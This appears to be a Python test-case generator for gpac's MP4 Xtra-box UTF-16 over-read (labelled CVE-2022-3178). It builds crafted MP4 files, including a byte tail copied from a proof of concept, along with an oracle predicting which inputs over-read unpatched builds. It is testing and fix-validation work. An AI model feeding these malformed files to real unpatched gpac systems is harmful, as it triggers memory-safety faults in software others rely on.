#!/usr/bin/env python3
"""Generate MP4 files that probe the Xtra-box UTF-16 over-read of gpac.cve-2022-3178.

Usage: python3 xtra3178_cases.py OUTDIR

Each file is a minimal ISO base media file: an `ftyp` box, one `Xtra` box
holding a single WM/Xtra tag with a controllable name, property type
(`prop_type`) and property payload, then a tail copied from the PoC that
makes MP4Box treat the file as incomplete-but-parsed, so the already-parsed
Xtra box is still dumped by `MP4Box -diso`.

gpac parses the Xtra box in xtra_box_read() (src/isomedia/box_code_base.c):
for a prop_size field > 4 it reads a u16 prop_type, subtracts 6, allocates
data2 = gf_malloc(prop_size+2) on the base (prop_size+3 after the developer
patch), reads `prop_size` payload bytes and zeroes the two (three) trailing
bytes. When the file is dumped (xtra_box_dump(), src/isomedia/box_dump.c),
a prop_type==0 payload is read as a UTF-16 string with gf_utf8_wcslen()
(src/utils/utf.c:438-442), which scans u16 values at even byte offsets from
the buffer start until it reads a zero u16.

The pinned oracle is that scan: the over-read happens iff prop_type==0 and
the aligned u16 scan over (payload followed by the two base terminator
bytes) finds no zero u16 within the prop_size+2 allocation. That is exactly
payload length odd, last payload byte non-zero, and no earlier even-aligned
zero u16: the terminating aligned u16 then sits at byte offset prop_size+1,
whose high byte prop_size+2 is one past the allocation. The developer patch
(prop_size+3) places an in-bounds aligned zero u16 at offset prop_size+1 for
every input, both parities.

OUTDIR/expected.tsv is the oracle, one row per input, with over_read_base
(whether the base build over-reads when the tag is dumped) derived from the
scan semantics above.
"""
import struct
import sys
from pathlib import Path

NAME = b"probe/name!!"  # 12 bytes, no zero byte

# Tail copied verbatim from the PoC (/testcase/poc1_hbo.dat, everything after
# its Xtra box): a moof box then further partial boxes ending incomplete. It
# makes MP4Box open the file as incomplete-but-parsed in dump mode, so the
# parsed Xtra box is dumped (and over-read) rather than the open failing. The
# tail is independent of the Xtra box that precedes it.
POC_TAIL = bytes.fromhex(
    "000000186d6f6f6600000000000000010000000c000000010000006063747473"
    "000011000000000a000000010000000200000000000000010000000400000001"
    "0500000100000018667479706d703432012a007e6d70343269736f6d00000008"
    "66726518667479706d703432012a0000000000000018ffff0000003c76776964"
    "703432690000010000010000110001000000600018667479706d703432012a00"
    "000000000000020950000000fedaa659110000000209500000000b0100020950")


def box(typ, payload):
    return struct.pack(">I", 8 + len(payload)) + typ + payload


def xtra_tag(name, prop_type, payload, prop_size_field=None):
    """Build one WM/Xtra tag.

    prop_size_field overrides the stored prop_size field (default
    len(payload)+6, the value xtra_box_read subtracts 6 from to get the
    payload length); it is used to reach the else branch (field<=4) and the
    u32 underflow (field 5 or 6).
    """
    name_size = len(name)
    payload_size = len(payload)
    box_payload_len = 18 + name_size + payload_size
    tag_size = box_payload_len
    if prop_size_field is None:
        prop_size_field = payload_size + 6
    b = b""
    b += struct.pack(">i", tag_size)
    b += struct.pack(">I", name_size)
    b += name
    b += struct.pack(">I", 0)              # flags
    b += struct.pack(">I", prop_size_field)
    b += struct.pack(">H", prop_type)
    b += payload
    assert len(b) == box_payload_len, (len(b), box_payload_len)
    return b


def mp4(prop_type, payload, prop_size_field=None):
    ftyp = box(b"ftyp", b"mp42" + struct.pack(">I", 0) + b"mp42isom")
    xtra = box(b"Xtra", xtra_tag(NAME, prop_type, payload, prop_size_field))
    return ftyp + xtra + POC_TAIL


def over_read_base(prop_type, payload):
    """Oracle: does the base build (prop_size+2) over-read when this tag is
    dumped on the UTF-16 path? Emulates gf_utf8_wcslen's even-offset u16 scan
    over the payload followed by two zero terminator bytes."""
    if prop_type != 0:
        return False  # hex-dump branch, no wcslen
    data = bytes(payload) + b"\x00\x00"   # base allocation = prop_size+2
    alloc = len(data)
    off = 0
    while off + 1 < alloc:                 # a full in-bounds u16 at offset off
        if (data[off] | (data[off + 1] << 8)) == 0:
            return False                   # terminates in bounds
        off += 2
    # off == alloc-1 (odd payload): the next u16 reads data[off] and one byte
    # past the +2 allocation -> over-read of 1 byte.
    return off == alloc - 1


def main():
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)
    cases = []  # (name, prop_type, payload, prop_size_field)

    # 1. neighbouring payload sizes, prop_type 0, all 'A' bytes (no zero short
    #    anywhere, last byte non-zero): odd sizes over-read on base, even safe.
    for n in list(range(0, 20)) + [33, 63, 101, 255]:
        cases.append((f"size_n{n:03d}", 0, b"A" * n, None))

    # 2. odd sizes with the last payload byte zero: the aligned u16 at offset
    #    n-1 is (0,0) and terminates in bounds, so no over-read even on base.
    for n in (1, 7, 15):
        cases.append((f"lastzero_n{n:03d}", 0, b"A" * (n - 1) + b"\x00", None))

    # 3. odd sizes with an aligned zero u16 early in the payload: the scan
    #    stops in bounds before the end.
    for n in (7, 15):
        pay = bytearray(b"A" * n)
        pay[2] = 0
        pay[3] = 0
        cases.append((f"earlyzero_n{n:03d}", 0, bytes(pay), None))

    # 4. odd sizes with a single zero byte at an ODD (unaligned) offset: the
    #    even-offset scan never sees it as a zero u16, so the over-read stands.
    for n in (7, 15):
        pay = bytearray(b"A" * n)
        pay[3] = 0           # odd offset
        cases.append((f"oddgap_n{n:03d}", 0, bytes(pay), None))

    # 5. non-zero prop_type (hex-dump branch) at odd sizes: no wcslen, safe.
    for n in (1, 15):
        cases.append((f"hextype_n{n:03d}", 3, b"A" * n, None))

    # 6. prop_size field <= 4: else branch, data2 stays NULL, wcslen(NULL)=0.
    for k in (0, 4):
        cases.append((f"smallfield_f{k:02d}", 0, b"", k))

    # 7. prop_size field 5 or 6: field>4 branch then prop_size-=6 underflows
    #    (u32) to a huge value for 5 (ISOM_DECREASE_SIZE_NO_ERR skips the box)
    #    or 0 for 6 (empty payload); residual integer-underflow probe.
    for k in (5, 6):
        cases.append((f"underflow_f{k:02d}", 0, b"", k))

    rows = []
    for name, pt, pay, field in cases:
        data = mp4(pt, pay, field)
        (outdir / f"{name}.dat").write_bytes(data)
        rows.append((name, pt, len(pay), field, over_read_base(pt, pay)))

    with (outdir / "expected.tsv").open("w") as f:
        f.write("case\tprop_type\tpayload\tfield\tover_read_base\n")
        for name, pt, n, field, ovr in rows:
            f.write(f"{name}\t{pt}\t{n}\t{field if field is not None else ''}\t{int(ovr)}\n")
    print(f"wrote {len(rows)} inputs to {outdir}")
    for name, pt, n, field, ovr in rows:
        print(f"  {name:18s} prop_type={pt} payload={n:3d} field={field} over_read_base={int(ovr)}")


if __name__ == "__main__":
    main()
